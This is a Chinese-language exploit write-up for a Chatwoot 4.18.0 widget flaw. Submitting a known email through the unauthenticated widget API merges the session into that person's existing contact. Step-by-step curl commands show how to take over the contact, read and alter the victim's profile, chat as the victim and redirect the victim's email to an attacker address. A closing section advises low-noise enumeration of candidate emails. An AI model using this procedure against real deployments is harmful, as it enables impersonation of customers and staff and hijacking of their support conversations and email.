# Chatwoot widget 预聊天邮箱未验证 → 既有联系人接管（4.18.0）

## 前置条件
- 目标暴露 Chatwoot widget，形如 `https://<support-host>/widget?website_token=<TOKEN>`。
- website_token 是公开的：前端 chunk 里 `chatwootSDK.run({websiteToken:"<TOKEN>"})`，或页面上的 widget 链接。
- 不需要任何账号。
- 需要知道一个**已存在**目标联系人的邮箱（客户邮箱、员工邮箱等）。

## 核心判据
> 用本会话新建的匿名 token 提交一个邮箱后，`PATCH /api/v1/widget/contact` 返回的 `id`
> 从"本会话新建 id"变成"该邮箱原有的 contact id" = 服务端按邮箱合并、未验证归属。

## 复现步骤（curl）

环境变量：
```
B=https://<support-host>
T=<WEBSITE_TOKEN>
```

### 0. 基线：确认 widget 活着
```
curl -s -o /dev/null -w '%{http_code}\n' "$B/widget?website_token=$T"
```

### 1. 取匿名身份 token（每次加载不同）
```
curl -s "$B/widget?website_token=$T" | grep -o "window.authToken = '[^']*'"
TOKEN=<上面的 JWT>
```

### 2. 新建会话专属 contact（基线 id）
```
curl -s "$B/api/v1/widget/contact?website_token=$T" \
  -H "X-Auth-Token: $TOKEN"
# 200 {"id":<NEW_ID>,"has_email":false,"has_name":true,...}
```

### 3. 触发按邮箱合并（漏洞点）
```
curl -s -X PATCH "$B/api/v1/widget/contact?website_token=$T" \
  -H "X-Auth-Token: $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<KNOWN_EMAIL>"}'
# 200 {"id":<VICTIM_ID>,...}  ← id 变了 = 已接管既有 contact
```
等价入口（一次完成建会话 + 合并）：
```
curl -s -X POST "$B/api/v1/widget/conversations?website_token=$T" \
  -H "X-Auth-Token: $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"contact":{"name":"<mark>","email":"<KNOWN_EMAIL>"},"message":{"content":"<mark>"}}'
# 响应 messages[0].sender.id == <VICTIM_ID>
```

### 4. 证明可读写受害者资料 + 以受害者身份发言
```
curl -s -X PATCH "$B/api/v1/widget/contact?website_token=$T" \
  -H "X-Auth-Token: $TOKEN" -H 'Content-Type: application/json' \
  -d '{"name":"<mark>","identifier":"<mark>"}'

curl -s "$B/api/v1/widget/messages?website_token=$T" \
  -H "X-Auth-Token: $TOKEN"
# sender: {"id":<VICTIM_ID>,"name":"<mark>","email":"<KNOWN_EMAIL>","identifier":"<mark>"}
```

### 5. 剥夺/重定向受害者邮箱
```
# 改走邮箱
curl -s -X PATCH "$B/api/v1/widget/contact?website_token=$T" \
  -H "X-Auth-Token: $TOKEN" -H 'Content-Type: application/json' \
  -d '{"email":"<ATTACKER_EMAIL>"}'
# 再取 messages：sender.email 已是攻击者邮箱

# 用受害者原邮箱开新 token 复测 → 返回全新 contact id，说明原 contact 已不持有该邮箱
```

## 影响
- 冒充受害者与客服对话（客服侧看到的是受害者的 name/identifier/email）。
- 读取/篡改受害者 contact 资料（identifier 常是业务用户 ID，可用于关联）。
- 释放或改走受害者邮箱 → 后续客服邮件/会话被重定向到攻击者。

## 判定与排除
- 命中：步骤 3 返回的 id ≠ 步骤 2 的 id，且等于该邮箱在系统里的既有 contact。
- 未命中：id 不变（该邮箱不存在，或该 Chatwoot 已做归属校验）。
- 常见干扰：token 失效（重新 GET /widget）；CDN 拦非浏览器 UA（补 UA）；widget 未开 pre-chat email 字段。

## 全量枚举注意（低噪声）
先用一个自建邮箱做基线 probe 并固定它，再逐个候选邮箱执行步骤 3，只观察 `id` 是否偏离本会话 id。
每个候选都用**新 token**，避免上一次合并影响判据；请求间隔 ≥1s。
